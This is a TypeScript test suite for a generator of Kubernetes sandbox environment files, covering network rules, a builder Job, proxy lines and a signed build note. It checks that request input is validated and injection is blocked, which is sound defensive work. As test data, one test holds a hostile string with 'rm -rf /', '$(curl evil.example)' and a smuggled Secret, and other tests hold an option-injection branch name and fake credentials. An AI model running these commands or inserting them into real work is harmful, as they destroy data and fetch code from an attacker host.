import { describe, expect, it } from "vitest";
import { parseAllDocuments } from "yaml";
import { readUnverifiedGitBuildNote, verifyGitBuildNote } from "xyne-claw-shared";
import { BUILD_NOTE_ANNOTATION } from "./build-note.js";
import {
  BUILDER_LABEL,
  ENVIRONMENT_LABEL,
  FINGERPRINT_ANNOTATION,
  GenerationRefused,
  generateEnvironmentFiles,
  generatedObjects,
  literalEnvValue,
} from "./generate.js";
import { parseSandboxEnvironmentPlatform } from "./platform.js";
import { environmentNames, parseEnvironmentSettings, profileFromSettings } from "./settings.js";
import { tarArchive } from "./tar.js";
import { TEST_CLUSTER, TEST_LISTS, TEST_NOTE_NOW, TEST_NOTE_PUBLIC_KEYS, TEST_NPM_MIRROR, TEST_PLATFORM_FILE, testBuildNote, testSettings } from "./test-fixtures.js";

type Json = Record<string, any>;

const generate = (overrides = {}, proxyPort: number | null = 3200, buildNote?: string) => {
  const settings = testSettings(overrides);
  return generateEnvironmentFiles({ settings, lists: TEST_LISTS, cluster: TEST_CLUSTER, requestId: "req-1", proxyPort, buildNote: buildNote ?? testBuildNote(settings) });
};

const podsOf = (namespace: string, podLabels: Json): Json => ({ namespaceSelector: { matchLabels: { "kubernetes.io/metadata.name": namespace } }, podSelector: { matchLabels: podLabels } });
/** The gateway POD's port: a network rule is checked after the Service has picked the pod. */
const GATEWAY_DOOR = { to: [podsOf("git-gateway", { app: "git-gateway" })], ports: [{ port: 8443, protocol: "TCP" }] };
const proxyDoor = (port: number): Json => ({ to: [podsOf("sandbox-egress", { app: "sandbox-egress" })], ports: [{ port, protocol: "TCP" }] });

const objectOf = (set: ReturnType<typeof generate>, kind: string): Json => {
  const found = generatedObjects(set).filter((entry) => entry.object["kind"] === kind);
  expect(found).toHaveLength(1);
  return found[0]!.object;
};

const policiesOf = (set: ReturnType<typeof generate>): Json[] =>
  generatedObjects(set).filter((entry) => entry.object["kind"] === "NetworkPolicy").map((entry) => entry.object as Json);
const linesOf = (set: ReturnType<typeof generate>, file: string): string | undefined => set.files.find((entry) => entry.path === `acme-web/${file}`)?.content;

/** Every place an object names a Secret. */
function secretRefs(value: unknown, path = ""): string[] {
  if (Array.isArray(value)) return value.flatMap((item, index) => secretRefs(item, `${path}[${index}]`));
  if (!value || typeof value !== "object") return [];
  return Object.entries(value as Json).flatMap(([key, child]) =>
    /^(secret|secretRef|secretKeyRef|secretName|imagePullSecrets)$/.test(key) ? [`${path}.${key}`] : secretRefs(child, `${path}.${key}`),
  );
}

describe("the platform file", () => {
  it("offers the form with lists alone, and says which cluster values are missing", () => {
    const platform = parseSandboxEnvironmentPlatform({ lists: TEST_PLATFORM_FILE.lists, cluster: null });
    expect(platform.lists).not.toBeNull();
    expect(platform.cluster).toBeNull();
    expect(platform.clusterProblems.length).toBeGreaterThan(0);
  });

  it("refuses an image named by a tag, a host the gateway does not name as a DNS name, and a note that would outlive the limit", () => {
    const cluster = structuredClone(TEST_PLATFORM_FILE.cluster) as Json;
    cluster.images.golden = "registry.example.net/workspace:latest";
    cluster.gatewayGitHosts = ["GitHub.com"];
    cluster.buildNoteDays = 400;
    const problems = parseSandboxEnvironmentPlatform({ lists: TEST_PLATFORM_FILE.lists, cluster }).clusterProblems.join("\n");
    expect(problems).toContain("cluster.images.golden");
    expect(problems).toContain("by digest");
    expect(problems).toContain("cluster.gatewayGitHosts.0");
    expect(problems).toContain("cluster.buildNoteDays");
  });

  it("refuses a form image that has no digest in the cluster part", () => {
    const lists = structuredClone(TEST_PLATFORM_FILE.lists) as Json;
    lists.images.other = { label: "Other" };
    const platform = parseSandboxEnvironmentPlatform({ lists, cluster: TEST_PLATFORM_FILE.cluster });
    expect(platform.cluster).toBeNull();
    expect(platform.clusterProblems).toEqual(["cluster.images.other: the form offers this image but it is not named here"]);
  });
});

describe("request settings", () => {
  const problemsOf = (overrides: Json): string[] => {
    const result = parseEnvironmentSettings({ ...testSettings(), ...overrides }, TEST_LISTS);
    return result.ok ? [] : result.problems;
  };

  it("accepts a complete request", () => {
    expect(parseEnvironmentSettings(testSettings(), TEST_LISTS)).toEqual({ ok: true, settings: testSettings() });
  });

  it("refuses a field that is not part of a request", () => {
    expect(problemsOf({ namespace: "kube-system" }).join()).toContain("Unrecognized key");
    expect(problemsOf({ serviceAccountName: "admin" }).length).toBeGreaterThan(0);
  });

  it.each(["Acme", "acme_web", "-acme", "acme-", "1acme", "a".repeat(41), "acme/../x"])("refuses the name %s", (name) => {
    expect(problemsOf({ name })[0]).toContain("name:");
  });

  it("refuses values that are not on the platform's lists", () => {
    expect(problemsOf({ image: "ubuntu:latest", diskSize: "900Gi", resources: "huge", warmCount: 9 })).toEqual([
      "image: not on the list of base images",
      "diskSize: not on the list of disk sizes",
      "resources: not on the list of CPU and memory sizes",
      "warmCount: must be between 0 and 2",
    ]);
  });

  it("refuses a repository address with a login, and never repeats the address", () => {
    const problems = problemsOf({ repos: [{ url: "https://someone:hunter2token@github.com/acme-org/app.git", branch: "main" }] });
    expect(problems).toHaveLength(1);
    expect(problems[0]).toContain("repos.0.url: carries a login");
    expect(problems[0]).not.toContain("hunter2token");
  });

  it("refuses two repositories in one folder, a repeated repository and a bad branch", () => {
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main" }, { url: "https://github.com/b/web.git", branch: "main" }] })).toEqual([
      "repos.1.folder: two repositories cannot share a folder",
    ]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main" }, { url: "https://github.com/a/web", branch: "dev", folder: "again" }] })).toEqual([
      "repos.1.url: this repository is listed twice",
    ]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main..dev" }] })).toEqual(["repos.0.branch: must be a branch name"]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "-b evil" }] })[0]).toContain("repos.0.branch");
  });

  it.each([
    ["*.example.com", "exact site name"],
    [".example.com", "exact site name"],
    ["203.0.113.7", "exact site name"],
    ["example.com:8443", "exact site name"],
    ["https://example.com", "exact site name"],
    ["github.com", "git goes through the gateway only"],
    ["api.github.com", "git goes through the gateway only"],
    ["metadata.google.internal", "inside name"],
    ["kubernetes.default.svc", "inside name"],
  ])("refuses the site %s", (domain, reason) => {
    expect(problemsOf({ internet: { packageManagers: false, domains: [domain] } })[0]).toContain(reason);
  });

  it("refuses a variable that would re-point the platform's wiring", () => {
    for (const name of ["HTTPS_PROXY", "NO_PROXY", "NPM_CONFIG_REGISTRY", "GIT_CONFIG_COUNT", "NIX_CONFIG", "LD_PRELOAD", "PATH", "WORKSPACE_TEMPLATE"]) {
      expect(problemsOf({ env: [{ name, value: "x" }] })).toEqual([`env.${name}: this name is kept for the platform`]);
    }
    expect(problemsOf({ env: [{ name: "https_proxy", value: "x" }] })[0]).toContain("env.0.name");
  });

  it("refuses a variable that looks like a secret, without repeating its value", () => {
    const byName = problemsOf({ env: [{ name: "NPM_TOKEN", value: "plainvalue123" }] });
    expect(byName).toEqual(["env.NPM_TOKEN: looks like a secret; a plain variable is visible to everything in the sandbox"]);
    const byValue = problemsOf({ env: [{ name: "REGISTRY", value: "ghp_abcdefghijklmnopqrstuvwxyz0123" }] });
    expect(byValue[0]).toContain("env.REGISTRY: looks like a secret");
    expect(byValue.join()).not.toContain("ghp_");
    expect(problemsOf({ env: [{ name: "DB", value: "postgres://app:pw12345@db.example.com/app" }] })[0]).toContain("looks like a secret");
  });

  it("refuses the workspace server's port, a low port and a port named twice", () => {
    expect(problemsOf({ ports: { ws: 8888 } })[0]).toContain("always open");
    expect(problemsOf({ ports: { ssh: 22 } })[0]).toContain("ports.ssh");
    expect(problemsOf({ ports: { a: 3000, b: 3000 } })).toEqual(["ports.b: this port is named twice"]);
  });

  it("writes the profile a run reads, on the environment's own template", () => {
    expect(profileFromSettings(testSettings())).toEqual({
      slug: "sandbox-acme-web-setup",
      name: "Acme web",
      description: "The Acme web app and its shared library.",
      repoUrl: "ssh://git@ssh.git.example.net/acme/web.git",
      defaultBranch: "main",
      cloneDepth: 1,
      workDir: "/workspace/web",
      template: "acme-web-workspace-template",
      steps: [{ type: "run", label: "migrate", cmd: "npm run migrate" }],
      ports: { web: 3000, api: 4000 },
      auxRepos: [{ name: "shared", url: "https://github.com/acme-org/shared-lib.git", defaultBranch: "release/1.x", workDir: "/workspace/shared" }],
    });
  });

  it("keeps every derived name inside a Kubernetes name", () => {
    for (const name of Object.values(environmentNames(`a${"b".repeat(39)}`))) expect(name.length).toBeLessThanOrEqual(63);
  });

  it("gives every environment and every builder its own egress class, whatever the name", () => {
    const names = ["web", "bake-web", "env-web", "web-bake", "bake", "ws", "git"];
    const classes = names.flatMap((name) => [environmentNames(name).egressClass, environmentNames(name).builderEgressClass]);
    expect(new Set(classes).size).toBe(classes.length);
    // and never a class somebody set up by hand under a plain name
    for (const name of names) expect(classes).not.toContain(name === "env-web" || name === "bake-web" ? "" : name);
  });
});

describe("generated files", () => {
  it("gives the full set: one object per file, in the units of the deploy repo", () => {
    expect(generate().files.map((file) => file.path)).toEqual([
      "acme-web/apply-notes.md",
      "acme-web/k8s/guardrails/sandboxes/NetworkPolicy.sandbox-egress-env-acme-web.yaml",
      "acme-web/k8s/guardrails/sandboxes/NetworkPolicy.sandbox-egress-bake-acme-web.yaml",
      "acme-web/k8s/bake/sandboxes/PersistentVolumeClaim.acme-web-golden-pvc.yaml",
      "acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml",
      "acme-web/k8s/golden/sandboxes/VolumeSnapshot.acme-web-golden-snap-v1.yaml",
      "acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml",
      "acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml",
      "acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml",
      "acme-web/proxy-config-lines.txt",
      "acme-web/proxy-service-lines.txt",
    ]);
  });

  it("gives an environment without internet no proxy port, no proxy lines and no proxy variables, and still its two network rules", () => {
    const set = generate({ internet: { packageManagers: false, domains: [] } }, null);
    expect(linesOf(set, "proxy-config-lines.txt")).toBeUndefined();
    expect(linesOf(set, "proxy-service-lines.txt")).toBeUndefined();
    for (const container of [objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0], objectOf(set, "Job").spec.template.spec.containers[0]]) {
      expect(container.env.filter((entry: Json) => /proxy/i.test(entry.name))).toEqual([]);
    }
    expect(policiesOf(set)).toHaveLength(2);
    for (const policy of policiesOf(set)) expect(policy.spec.egress).toEqual([GATEWAY_DOOR]);
  });

  it("gives the same bytes for the same settings, and another fingerprint for another setting", () => {
    expect(generate()).toEqual(generate());
    expect(generate({ warmCount: 2 }).fingerprint).not.toBe(generate().fingerprint);
    expect(generate({}, 3202).fingerprint).not.toBe(generate().fingerprint);
  });

  it("another build note changes the builder file only, and not the fingerprint", () => {
    const other = generate({}, 3200, testBuildNote(testSettings(), { days: 30 }));
    expect(other.fingerprint).toBe(generate().fingerprint);
    const changed = other.files.filter((file, index) => file.content !== generate().files[index]!.content).map((file) => file.path);
    expect(changed).toEqual(["acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml"]);
  });

  it("writes one object per file, each in the fixed namespace with the fingerprint and the environment label", () => {
    const set = generate();
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      const docs = parseAllDocuments(file.content);
      expect(docs).toHaveLength(1);
      const object = docs[0]!.toJS() as Json;
      expect(object.metadata.namespace).toBe("sandboxes");
      expect(object.metadata.annotations[FINGERPRINT_ANNOTATION]).toBe(set.fingerprint);
      expect(object.metadata.labels[ENVIRONMENT_LABEL]).toBe("acme-web");
      expect(file.content).toContain(`# Settings fingerprint: ${set.fingerprint}`);
    }
  });

  it("builds a template with no Secret, no cluster token, no DNS and only the named ports", () => {
    const template = objectOf(generate(), "SandboxTemplate");
    const pod = template.spec.podTemplate.spec;
    expect(secretRefs(template)).toEqual([]);
    expect(pod.automountServiceAccountToken).toBe(false);
    expect(pod.enableServiceLinks).toBe(false);
    expect(pod.serviceAccountName).toBeUndefined();
    expect(pod.hostNetwork).toBeUndefined();
    expect(pod.dnsPolicy).toBe("None");
    expect(pod.dnsConfig.nameservers).toEqual(["127.0.0.1"]);
    expect(pod.hostAliases).toEqual([{ ip: "127.0.0.1", hostnames: ["localhost", "postgres", "redis"] }]);
    expect(pod.runtimeClassName).toBe("sandbox-vm");
    expect(pod.nodeSelector).toEqual({ "example.com/pool": "{name:sandbox_pool}" });
    expect(pod.tolerations).toEqual([{ key: "workload", value: "sandboxes", effect: "NoSchedule" }]);
    expect(template.spec.networkPolicyManagement).toBe("Unmanaged");
    expect(template.spec.envVarsInjectionPolicy).toBe("Disallowed");
    expect(template.spec.podTemplate.metadata.labels).toEqual({ [ENVIRONMENT_LABEL]: "acme-web", "example.com/egress": "env-acme-web" });
    const container = pod.containers[0];
    expect(container.ports).toEqual([{ containerPort: 8888 }, { containerPort: 3000 }, { containerPort: 4000 }]);
    expect(container.image).toBe(TEST_CLUSTER.images["golden"]);
    expect(container.securityContext).toMatchObject({ runAsNonRoot: true, privileged: false, allowPrivilegeEscalation: false, capabilities: { drop: ["ALL"] } });
    expect(container.resources).toEqual(TEST_LISTS.resourceSizes["standard"]!.sandbox);
    expect(pod.volumes.map((volume: Json) => volume.configMap?.name)).toEqual(["prebake-acme-web", "git-gateway-ca"]);
  });

  it("sends every address form of every git host to the gateway, over HTTPS and under its own CA", () => {
    const env: Json[] = objectOf(generate(), "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    const git = Object.fromEntries(env.filter((entry) => entry.name.startsWith("GIT_")).map((entry) => [entry.name, entry.value]));
    expect(git["GIT_SSL_CAINFO"]).toBe("/etc/git-gateway-ca/ca.crt");
    expect(git["GIT_CONFIG_COUNT"]).toBe("6");
    expect(Object.keys(git)).toHaveLength(14);
    const rewrites = [0, 1, 2, 3, 4, 5].map((index) => [git[`GIT_CONFIG_VALUE_${index}`], git[`GIT_CONFIG_KEY_${index}`]]);
    expect(rewrites).toEqual([
      ...["git@git.example.net:", "https://git.example.net/", "ssh://git@git.example.net/"].map((from) => [from, "url.https://{name:git_gateway}/git.example.net/.insteadOf"]),
      ...["git@github.com:", "https://github.com/", "ssh://git@github.com/"].map((from) => [from, "url.https://{name:git_gateway}/github.com/.insteadOf"]),
    ]);
  });

  it("puts the platform's variables after a person's, so none can be replaced", () => {
    const env: Json[] = objectOf(generate(), "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    const names = env.map((entry) => entry.name);
    expect(names.indexOf("APP_MODE")).toBeLessThan(names.indexOf("WORKSPACE_TEMPLATE"));
    expect(names.indexOf("APP_MODE")).toBeLessThan(names.indexOf("HTTPS_PROXY"));
    expect(env.find((entry) => entry.name === "HTTPS_PROXY")!.value).toBe("http://192.0.2.12:3200");
    expect(env.find((entry) => entry.name === "NO_PROXY")!.value).toBe("localhost,127.0.0.1,::1,{name:git_gateway}");
    expect(env.find((entry) => entry.name === "NPM_CONFIG_REGISTRY")!.value).toBe("https://registry.npmjs.org/");
    const nix = env.find((entry) => entry.name === "NIX_CONFIG")!.value as string;
    expect(nix).toContain("require-sigs = true");
    expect(nix).toContain("accept-flake-config = false");
  });

  it("takes the snapshot's name from one place", () => {
    const set = generate();
    const snapshot = objectOf(set, "VolumeSnapshot");
    expect(snapshot.metadata.name).toBe("acme-web-golden-snap-v1");
    expect(snapshot.spec.source.persistentVolumeClaimName).toBe(objectOf(set, "PersistentVolumeClaim").metadata.name);
    expect(objectOf(set, "SandboxTemplate").spec.volumeClaimTemplates[0].spec.dataSource.name).toBe("acme-web-golden-snap-v1");
    expect(objectOf(set, "SandboxWarmPool").spec).toEqual({ replicas: 1, sandboxTemplateRef: { name: "acme-web-workspace-template" } });
  });

  it("gives the builder no git key and no Secret: its clone step has the disk, a memory folder and the gateway's CA", () => {
    const set = generate();
    const job = objectOf(set, "Job");
    const pod = job.spec.template.spec;
    for (const { object } of generatedObjects(set)) expect(secretRefs(object)).toEqual([]);
    expect(pod.volumes).toEqual([
      { name: "workspace", persistentVolumeClaim: { claimName: "acme-web-golden-pvc" } },
      { name: "clone-home", emptyDir: { medium: "Memory", sizeLimit: "16Mi" } },
      { name: "git-gateway-ca", configMap: { name: "git-gateway-ca", defaultMode: 0o444, items: [{ key: "ca.crt", path: "ca.crt" }] } },
    ]);
    const clone = pod.initContainers[0];
    const build = pod.containers[0];
    expect(clone.volumeMounts).toEqual([
      { name: "workspace", mountPath: "/home/nixuser/workspace" },
      { name: "clone-home", mountPath: "/tmp/clone-home" },
      { name: "git-gateway-ca", mountPath: "/etc/git-gateway-ca", readOnly: true },
    ]);
    expect(clone.env.map((entry: Json) => entry.name)).toEqual(["BUILD_REPOS"]);
    expect(build.volumeMounts).toEqual([{ name: "workspace", mountPath: "/home/nixuser/workspace" }]);
    expect(pod.automountServiceAccountToken).toBe(false);
    expect(pod.enableServiceLinks).toBe(false);
    expect(job.spec.activeDeadlineSeconds).toBe(7200);
    // a finished Job that removed itself would be made, and run, again by the next apply of the deploy repo
    expect(job.spec.ttlSecondsAfterFinished).toBeUndefined();
    expect(job.spec.template.metadata.labels).toEqual({ [ENVIRONMENT_LABEL]: "acme-web", [BUILDER_LABEL]: "true", "example.com/egress": "bake-acme-web" });
    expect(build.securityContext.runAsNonRoot).toBe(true);
    expect(clone.securityContext.runAsNonRoot).toBe(true);
    // no pod is told where a git host is: the builder's hosts file is the sandbox's
    expect(pod.hostAliases).toEqual(objectOf(set, "SandboxTemplate").spec.podTemplate.spec.hostAliases);
    expect(JSON.stringify(set.files)).not.toContain("198.51.100.");
  });

  it("puts the signed build note on the Job only, and the gateway accepts it for that Job", () => {
    const set = generate();
    const job = objectOf(set, "Job");
    const note = job.metadata.annotations[BUILD_NOTE_ANNOTATION];
    expect(note).toBe(testBuildNote(testSettings()));
    // not on the pod (a pod's own annotations are readable from inside it) and on no other object
    expect(job.spec.template.metadata.annotations[BUILD_NOTE_ANNOTATION]).toBeUndefined();
    for (const { object } of generatedObjects(set)) {
      if (object["kind"] !== "Job") expect(JSON.stringify(object)).not.toContain(BUILD_NOTE_ANNOTATION);
    }
    // what git-gateway does with it: the Job's own name and namespace, the profile's two repos, fetch only
    const checked = verifyGitBuildNote(note, { keys: TEST_NOTE_PUBLIC_KEYS, expected: { job: job.metadata.name, namespace: job.metadata.namespace }, now: TEST_NOTE_NOW + 60 });
    expect(checked.ok && checked.note.repos).toEqual(["git.example.net/acme/web", "github.com/acme-org/shared-lib"]);
    expect(readUnverifiedGitBuildNote(note)).toMatchObject({ ok: true, payload: { env: "acme-web", exp: TEST_NOTE_NOW + 90 * 86_400 } });
  });

  it("clones only the profile's repositories, through the gateway, with a fixed script", () => {
    const pod = objectOf(generate(), "Job").spec.template.spec;
    const cloneEnv = Object.fromEntries(pod.initContainers[0].env.map((entry: Json) => [entry.name, entry.value]));
    expect(cloneEnv["BUILD_REPOS"]).toBe(
      [
        "web|main|https://{name:git_gateway}/git.example.net/acme/web.git",
        "shared|release/1.x|https://{name:git_gateway}/github.com/acme-org/shared-lib.git",
      ].join("\n"),
    );
    const buildEnv = Object.fromEntries(pod.containers[0].env.map((entry: Json) => [entry.name, entry.value]));
    expect(buildEnv["BUILD_FOLDERS"]).toBe("web shared");
    expect(buildEnv["BUILD_MAIN_FOLDER"]).toBe("web");
    const script: string = pod.initContainers[0].command[2];
    for (const setting of ["credential.helper=", "http.followRedirects=false", "protocol.allow=never", "protocol.https.allow=always", "http.sslVerify=true", "http.sslCAInfo=/etc/git-gateway-ca/ca.crt", "core.hooksPath=/dev/null", "core.fsmonitor=false"]) {
      expect(script).toContain(`-c ${setting}`);
    }
    expect(script).not.toMatch(/\bssh\b|GIT_SSH|known_hosts|private_key/);
    expect(script).not.toContain("acme");
  });

  it("keeps free text as a value: it cannot add a field, an object or a script line", () => {
    const hostile = 'echo hi\n---\napiVersion: v1\nkind: Secret\nmetadata: {name: x}\n"; rm -rf / #\n$(curl evil.example)';
    const set = generate({ extraBuildCommands: hostile, description: "a: b\n---\nkind: Secret", env: [{ name: "NOTE", value: "x\"\n  - name: HTTPS_PROXY" }] });
    expect(generatedObjects(set).map((entry) => entry.object["kind"])).toEqual([
      "NetworkPolicy", "NetworkPolicy", "PersistentVolumeClaim", "Job", "VolumeSnapshot", "ConfigMap", "SandboxTemplate", "SandboxWarmPool",
    ]);
    const build = objectOf(set, "Job").spec.template.spec.containers[0];
    expect(build.env.find((entry: Json) => entry.name === "EXTRA_BUILD_COMMANDS").value).toBe(literalEnvValue(hostile));
    expect(build.command[2]).toBe(objectOf(generate(), "Job").spec.template.spec.containers[0].command[2]);
    const env: Json[] = objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    expect(env.filter((entry) => entry.name === "HTTPS_PROXY")).toHaveLength(1);
  });

  it("keeps words kubectl would read as true, false or a number as text", () => {
    const words = ["no", "yes", "on", "off", "y", "n", "1_000", "0x1f", "1:30", "null", "~", "010", "1e3", "2026-01-01"];
    const set = generate({
      name: "on",
      env: [...words.map((value, index) => ({ name: `WORD_${index}`, value })), { name: "N", value: "y" }],
      repos: [{ url: "https://github.com/acme-org/shared-lib.git", branch: "main", folder: "no" }],
    });
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      expect(parseAllDocuments(file.content, { version: "1.1" }).map((doc) => doc.toJS())).toEqual(parseAllDocuments(file.content).map((doc) => doc.toJS()));
    }
    const file = set.files.find((entry) => entry.path.endsWith("SandboxTemplate.on-workspace-template.yaml"))!;
    const template = parseAllDocuments(file.content, { version: "1.1" })[0]!.toJS() as Json;
    expect(template.metadata.labels[ENVIRONMENT_LABEL]).toBe("on");
    const env: Json[] = template.spec.podTemplate.spec.containers[0].env;
    expect(words.map((_, index) => env.find((entry) => entry.name === `WORD_${index}`)!.value)).toEqual(words);
    expect(env.find((entry) => entry.name === "N")!.value).toBe("y");
  });

  it("writes text with a tab or an accent on one quoted line: the deploy tool's reader refuses a block that starts with a tab", () => {
    const typed = "\tmake all\n\techo é ✓ 🙂\n  indented";
    const set = generate({ extraBuildCommands: typed });
    const build = objectOf(set, "Job").spec.template.spec.containers[0];
    expect(build.env.find((entry: Json) => entry.name === "EXTRA_BUILD_COMMANDS").value).toBe(typed);
    const job = set.files.find((file) => file.path.endsWith("Job.acme-web-golden-builder.yaml"))!.content;
    expect(job).toContain('value: "\\tmake all\\n\\techo é ✓ 🙂\\n  indented"\n');
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) expect(file.content).not.toContain("\t");
  });

  it.each(["0o17", "010", "0x1F", "1_000", "1e3", "12:30:45", "2026-01-01", "no", "on", "y", "~", "null", ".inf", "=", "<<"])("keeps the typed value %s as text", (value) => {
    const set = generate({ env: [{ name: "APP_MODE", value }] });
    const env = objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    expect(env.find((entry: Json) => entry.name === "APP_MODE").value).toBe(value);
  });

  it("writes a value so that Kubernetes hands it over as typed", () => {
    // what Kubernetes does: "$$" is one "$", "$(NAME)" is filled in when NAME is set, anything else stays
    const kubernetes = (text: string, vars: Record<string, string>): string =>
      text.replace(/\$\$|\$\(([^)]*)\)/g, (all, name?: string) => (all === "$$" ? "$" : name !== undefined && name in vars ? vars[name]! : all));
    for (const typed of ["echo $$(id) $(APP_MODE)", "$$", "a$", "$$$", "$HOME $$HOME", "$(A)$$(B)", "${X}", "cost: 5$"]) {
      expect(kubernetes(literalEnvValue(typed), { APP_MODE: "development", A: "1", B: "2" })).toBe(typed);
    }
  });

  it("writes two complete network rules: the router in, and the gateway and each pod's own proxy port out", () => {
    const [sandbox, builder] = policiesOf(generate());
    expect(sandbox!.metadata.name).toBe("sandbox-egress-env-acme-web");
    expect(sandbox!.spec).toEqual({
      podSelector: { matchLabels: { [ENVIRONMENT_LABEL]: "acme-web", "example.com/egress": "env-acme-web" } },
      policyTypes: ["Ingress", "Egress"],
      ingress: [{ from: [podsOf("sandboxes", { app: "sandbox-router" })] }],
      egress: [GATEWAY_DOOR, proxyDoor(3200)],
    });
    expect(builder!.metadata.name).toBe("sandbox-egress-bake-acme-web");
    expect(builder!.spec).toEqual({
      podSelector: { matchLabels: { [ENVIRONMENT_LABEL]: "acme-web", [BUILDER_LABEL]: "true", "example.com/egress": "bake-acme-web" } },
      policyTypes: ["Ingress", "Egress"],
      egress: [GATEWAY_DOOR, proxyDoor(3201)],
    });
  });

  it("gives the proxy one port and one list for the sandboxes, and another for the builder", () => {
    const set = generate();
    expect(linesOf(set, "proxy-config-lines.txt")).toBe(
      [
        "# Sandbox environment acme-web (request req-1): its sandboxes",
        "http_port 3200 name=env-acme-web",
        "acl tpl_env_acme_web myportname env-acme-web",
        "acl dst_env_acme_web dstdomain -n packages.example.com pypi.org static.crates.io",
        "http_access allow CONNECT SSL_ports tpl_env_acme_web dst_env_acme_web",
        "# Sandbox environment acme-web (request req-1): its builder, while the disk is built",
        "http_port 3201 name=bake-acme-web",
        "acl tpl_bake_acme_web myportname bake-acme-web",
        "acl dst_bake_acme_web dstdomain -n packages.example.com pypi.org registry.npmjs.org static.crates.io",
        "http_access allow CONNECT SSL_ports tpl_bake_acme_web dst_bake_acme_web",
        "",
      ].join("\n"),
    );
    const ports = parseAllDocuments(linesOf(set, "proxy-service-lines.txt")!)[0]!.toJS() as Json[];
    expect(ports).toEqual([
      { name: "env-3200", port: 3200, targetPort: 3200, protocol: "TCP" },
      { name: "bake-3201", port: 3201, targetPort: 3201, protocol: "TCP" },
    ]);
    for (const port of ports) expect(port["name"].length).toBeLessThanOrEqual(15); // the most Kubernetes takes for a port's name
    const builderEnv: Json[] = objectOf(set, "Job").spec.template.spec.containers[0].env;
    expect(builderEnv.find((entry) => entry.name === "HTTPS_PROXY")!.value).toBe("http://192.0.2.12:3201");
  });

  it("uses the npm mirror when the cluster has one, and opens its door in both network rules", () => {
    const settings = testSettings();
    const cluster = { ...TEST_CLUSTER, services: { ...TEST_CLUSTER.services, npmMirror: TEST_NPM_MIRROR } };
    const set = generateEnvironmentFiles({ settings, lists: TEST_LISTS, cluster, requestId: "req-1", proxyPort: 3200, buildNote: testBuildNote(settings) });
    const env: Json[] = objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    expect(env.find((entry) => entry.name === "NPM_CONFIG_REGISTRY")!.value).toBe("http://192.0.2.11:4873/");
    expect(env.find((entry) => entry.name === "NO_PROXY")!.value).toBe("localhost,127.0.0.1,::1,{name:git_gateway},192.0.2.11");
    for (const policy of policiesOf(set)) expect(policy.spec.egress[1]).toEqual({ to: [podsOf("sandboxes", { app: "npm-mirror" })], ports: [{ port: 4873, protocol: "TCP" }] });
  });

  it("holds no placeholder but the platform's own, in the scripts too", () => {
    const found = new Set(generate().files.flatMap((file) => [...file.content.matchAll(/\{[a-z_]+(?::[a-z0-9_-]+)*\}/g)].map((match) => match[0])));
    expect([...found].sort()).toEqual(["{name:git_gateway}", "{name:sandbox_pool}"]);
  });

  it("writes notes that put the snapshot after the build, name every file once, and explain the build note", () => {
    const set = generate();
    const notes = linesOf(set, "apply-notes.md")!;
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      expect(notes.split(`stacks/example/${file.path.slice("acme-web/".length)}`)).toHaveLength(2);
    }
    const at = (text: string): number => {
      expect(notes).toContain(text);
      return notes.indexOf(text);
    };
    expect(at("NetworkPolicy.sandbox-egress-env")).toBeLessThan(at("Job.acme-web-golden-builder.yaml"));
    expect(at("has finished, and read its log")).toBeLessThan(at("VolumeSnapshot.acme-web"));
    // every environment adds its own snapshot to the cluster's rule, by name: it is no step for the cluster's first one only
    expect(at("by its exact name and not as a pattern: `acme-web-golden-snap-v1`")).toBeGreaterThan(at("## Add and apply, in this order"));
    expect(notes).toContain("Without it this environment's sandboxes cannot start.");
    expect(notes).toContain("- `registry.npmjs.org` (the builder only)");
    expect(notes).toContain("## The build note");
    expect(notes).toContain("works for 90 days");
    expect(notes).toContain("/claw/api/v1/admin/sandbox-environment-requests/req-1/renew-build-note");
  });

  it("refuses a repository on a git host the gateway does not serve, a missing proxy port and a port outside the range", () => {
    expect(() => generate({ repos: [{ url: "https://gitlab.example.org/acme/web.git", branch: "main" }] })).toThrow(GenerationRefused);
    expect(() => generate({}, null)).toThrow("no proxy port");
    expect(() => generate({}, 9999)).toThrow("outside the platform's range");
    // the last port of the range has no neighbour for the builder
    expect(() => generate({}, 3209)).toThrow("outside the platform's range");
  });
});

describe("the download", () => {
  it("is a tar file that holds every file, byte for byte", () => {
    const set = generate();
    const archive = tarArchive(set.files, new Date("2026-12-14T00:00:00Z"));
    expect(archive.length % 512).toBe(0);
    let offset = 0;
    const read: Array<{ path: string; content: string }> = [];
    while (archive[offset] !== 0) {
      const header = archive.subarray(offset, offset + 512);
      const text = (from: number, length: number) => header.subarray(from, from + length).toString("utf8").replace(/\0.*$/, "");
      const size = parseInt(text(124, 12), 8);
      const stored = parseInt(text(148, 8), 8);
      const blank = Buffer.from(header);
      blank.fill(" ", 148, 156);
      expect(blank.reduce((sum, byte) => sum + byte, 0)).toBe(stored);
      expect(text(257, 5)).toBe("ustar");
      read.push({ path: `${text(345, 155)}/${text(0, 100)}`, content: archive.subarray(offset + 512, offset + 512 + size).toString("utf8") });
      offset += 512 + Math.ceil(size / 512) * 512;
    }
    expect(read).toEqual(set.files.map((file) => ({ path: file.path, content: file.content })));
    expect(tarArchive(set.files, new Date("2026-12-14T00:00:00Z")).equals(archive)).toBe(true);
    expect(() => tarArchive([{ path: "../escape.yaml", content: "" }], new Date(0))).toThrow();
  });
});
